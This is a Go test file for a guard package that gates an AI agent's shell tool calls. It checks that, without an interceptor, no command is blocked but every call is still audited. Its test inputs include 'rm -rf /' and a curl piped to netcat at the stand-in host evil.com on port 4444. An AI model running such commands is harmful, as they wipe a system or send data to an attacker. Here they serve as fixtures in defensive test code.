package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// Un guard sin interceptor ya no bloquea nada de forma fija: el control de acciones
// destructivas o de exfiltración pasó a las reglas de intercepción de la base de datos (ver
// db.seedDefaultInterceptRulesV2). PreToolUse debe dejar pasar todos los comandos y aun así
// registrarlos en el log de auditoría.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// la auditoría sigue registrando cada llamada controlada
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse
